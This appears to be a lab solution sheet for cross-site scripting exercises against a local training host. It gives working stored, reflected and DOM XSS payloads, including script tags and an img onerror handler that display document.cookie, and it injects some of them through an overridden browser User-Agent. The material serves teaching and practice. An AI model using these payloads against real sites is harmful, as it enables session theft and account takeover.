## 11.1
```bash
#Open a new tab in Firefox and enter about:config
#Search for general.useragent.override and create it as a String
#Set its value to:
<u>XSS</u>
#Open http://192.168.100.111/ in the browser
#Select the Stored XSS tab
#Enter "test" in the message field and click Send!
#XSS is displayed as underlined text in the User-Agent field
#Task completes automatically
#Reset general.useragent.override in about:config
```


## 11.2
```bash
#Open a new tab in Firefox and enter about:config
#Search for general.useragent.override and create it as a String
#Set its value to:
<script>alert('XSS')</script>
#Open http://192.168.100.111/ in the browser
#Select the Stored XSS tab
#Enter "test" in the message field and click Send!
#An alert displaying XSS appears
#Click OK
#Task completes automatically
#Reset general.useragent.override in about:config
```

## 11.3
```bash
#Open a new tab in Firefox and enter about:config
#Search for general.useragent.override and create it as a String
#Set its value to:
<script>alert(document.cookie)</script>
#Open http://192.168.100.111/ in the browser
#Select the Stored XSS tab
#Enter "test" in the message field and click Send!
#An alert displaying the cookie appears
#Click OK
#Task completes automatically
#Reset general.useragent.override in about:config
```

## 11.4
```bash
#Open http://192.168.100.111/reflected/?name=<script>alert%28document.cookie%29<%2Fscript> in the browser
#Should work lul
```

## 11.5
```bash
#Open http://192.168.100.111/dom/ in the browser
#Enter the following payload in the favourite music field:
<img src="nonexistenterror" onerror="alert(document.cookie)">
#Click Poll! (an alert displaying the test cookie appears)
#Click OK
#If the task does not complete automatically, open http://192.168.100.11/status and submit the flag on the platform
```
